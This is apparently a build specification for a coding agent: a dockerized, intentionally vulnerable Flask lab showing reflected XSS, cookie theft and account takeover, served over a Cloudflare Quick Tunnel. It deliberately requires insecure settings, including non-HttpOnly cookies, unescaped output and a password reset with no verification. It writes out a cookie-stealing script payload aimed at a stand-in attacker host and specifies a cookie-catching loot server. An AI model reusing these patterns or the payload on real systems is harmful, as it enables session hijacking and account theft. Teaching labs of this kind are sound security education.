Build a dockerized vulnerable web application that demonstrates the complete attack chain: Reflected XSS → Cookie Theft → Session Hijacking → Account Takeover → Password Reset. The lab must be accessible via Cloudflare Quick Tunnel and managed through a single lab.sh script.

Agent Guidelines
Security boundary: This is an intentionally vulnerable lab. Never reuse the vulnerable patterns in production code. Add prominent warnings in the README and UI.

Cookie configuration: The session cookie must be set with HttpOnly=false so JavaScript can read document.cookie. This is the core vulnerability.

Password reset flaw: The password reset endpoint must accept the hijacked session cookie as sufficient authentication—no additional verification (no email token, no security question, no current password check).

Port allocation: Use port 8080 for the web app (avoid conflicts with common dev servers). The lab.sh script should check if the port is free before starting.

No external dependencies at runtime: Everything must run inside Docker. The only host requirement is Docker and cloudflared (which lab.sh can auto-download if missing).

Commands
bash
# Build and start the lab (includes Cloudflare tunnel)
./lab.sh up

# Stop the lab (preserves volumes for inspection)
./lab.sh down

# Full teardown (removes containers, volumes, and tunnel)
./lab.sh clean

# View logs (web app + tunnel URL)
./lab.sh logs

# Show the current tunnel URL only
./lab.sh url
Technology Stack
Component	Choice	Rationale
Web framework	Flask (Python)	Minimal, readable, easy to audit for the vulnerability
Session management	Flask signed cookies	SESSION_COOKIE_HTTPONLY=False
Database	SQLite (in-memory or file)	Zero setup, easy reset
Tunnel	cloudflared quick tunnel	No account required
Container	Docker + Compose	Single docker compose up
Folder Architecture
text
xss-cookie-lab/
├── AGENTS.md                 # This file
├── lab.sh                    # Single entrypoint script
├── docker-compose.yml        # Web app service definition
├── Dockerfile                # Flask app image
├── requirements.txt          # Flask only
├── app/
│   ├── __init__.py
│   ├── app.py                # Main application (vulnerable)
│   ├── templates/
│   │   ├── base.html
│   │   ├── login.html
│   │   ├── profile.html      # XSS injection point + password reset form
│   │   └── search.html       # Reflected XSS injection point
│   └── static/
│       └── style.css
├── attacker/
│   └── loot_server.py        # Optional: simple cookie catcher (port 9999)
└── README.md                 # Attack walkthrough (for humans)
Vulnerable Application Design
Routes
Route	Method	Purpose	Vulnerability
/login	GET, POST	Authenticate user	Sets session cookie (HttpOnly=false)
/search	GET	Search page	Reflected XSS via q parameter (unescaped)
/profile	GET	User profile	Displays username (stored XSS if username is attacker-controlled)
/reset-password	POST	Change password	No auth check beyond session cookie
/logout	GET	Clear session	—
The Attack Chain (exact flow)
Victim logs in → server sets session cookie with HttpOnly=False.

Attacker crafts URL: http://<tunnel>/search?q=<script>fetch('http://<attacker>/steal?c='+document.cookie)</script>

Victim opens link → script executes in victim's browser → cookie sent to attacker's loot server.

Attacker copies stolen cookie → uses it to authenticate to /profile or /reset-password.

Attacker POSTs to /reset-password with new_password=hacked and the stolen cookie → password changed.

Victim is locked out.

Critical Implementation Details
Session cookie: Flask config SESSION_COOKIE_HTTPONLY = False. Also set SESSION_COOKIE_SAMESITE = None if using the tunnel (HTTPS).

Search endpoint: Render q directly in the HTML template without Jinja2 autoescaping. Use {{ q | safe }} or pass through Markup().

Password reset: Accept POST /reset-password with JSON or form data { "new_password": "..." }. The handler must only check session.get('user_id')—if present, allow the reset. No CSRF token, no current password verification.

Loot server: Include a minimal Flask app on port 9999 that logs any GET request query parameters to stdout and returns a 1x1 GIF. The attacker uses this to capture cookies.

lab.sh Specification
The script must support four subcommands: up, down, clean, logs, url.

up behavior
Check docker and docker compose are available.

Check if port 8080 is free; if not, exit with a clear error.

Run docker compose up --build -d.

Wait for the web app to respond on http://localhost:8080 (retry loop, max 30 seconds).

Start cloudflared tunnel --url http://localhost:8080 in the background, redirecting stderr to a log file.

Parse the tunnel URL from the log (pattern: https://.*\.trycloudflare\.com).

Print the URL to stdout and save it to .tunnel_url for later retrieval.

If cloudflared is not installed, download the Linux amd64 binary to ./bin/cloudflared and use that.

down behavior
Kill the cloudflared process (find by PID file or pkill -f "cloudflared tunnel --url http://localhost:8080").

Run docker compose down (keep volumes).

Remove .tunnel_url and PID files.

clean behavior
Same as down, plus docker compose down -v (remove volumes).

Remove ./bin/cloudflared if it was downloaded.

Remove all generated files (.tunnel_url, logs, PID files).

url behavior
If .tunnel_url exists and the tunnel process is alive, print the URL.

Otherwise print "No active tunnel. Run ./lab.sh up first."

logs behavior
Show docker compose logs -f for the web app.

Tail the cloudflared log file in parallel (or just print the last 20 lines and the URL).

Cloudflare Tunnel Integration
Use a Quick Tunnel (no account, no config file). The command is:

bash
cloudflared tunnel --url http://localhost:8080
The URL appears in stderr output like:

text
https://random-words-here.trycloudflare.com
Parse it with:

bash
grep -oE 'https://[a-zA-Z0-9-]+\.trycloudflare\.com' tunnel.log | head -1
Important: Quick Tunnels have limitations—no uptime guarantee, 200 concurrent request limit, and no SSE support. For a lab, this is acceptable.

Security Warnings (include in README)
Do not expose this lab to the public internet without the tunnel. The tunnel makes it publicly reachable; anyone with the URL can access it.

The tunnel URL is unauthenticated. Add a note that the lab is ephemeral and should be torn down immediately after use.

Never run this on a machine with sensitive data. The container has no isolation beyond Docker.

The vulnerable code is educational only. Copying it into any real project is dangerous.

Verification Checklist (for the agent to self-test)
After building, verify:

curl http://localhost:8080/search?q=<script>alert(1)</script> returns HTML containing the unescaped <script> tag.

Login sets a session cookie with HttpOnly not set (check Set-Cookie header via curl -v).

POST /reset-password with a valid session cookie returns 200 and changes the password.

POST /reset-password without a cookie returns 401 or 403.

./lab.sh up prints a https://*.trycloudflare.com URL.

./lab.sh clean removes all containers and the tunnel process.

Common Pitfalls
Flask session cookie defaults to HttpOnly=True. You must explicitly set app.config['SESSION_COOKIE_HTTPONLY'] = False.

Jinja2 autoescaping is on by default. For the reflected XSS, you must use |safe or disable autoescape for that specific template.

Cloudflared binary download: The script must handle the case where cloudflared is not on PATH. Download from https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-amd64.

Tunnel process cleanup: cloudflared may spawn child processes. Use pkill -f "cloudflared tunnel" or track the PID explicitly.

Port 8080 conflict: Many services use 8080. The script should check with lsof -i :8080 or ss -tlnp | grep :8080 and exit early if occupied.
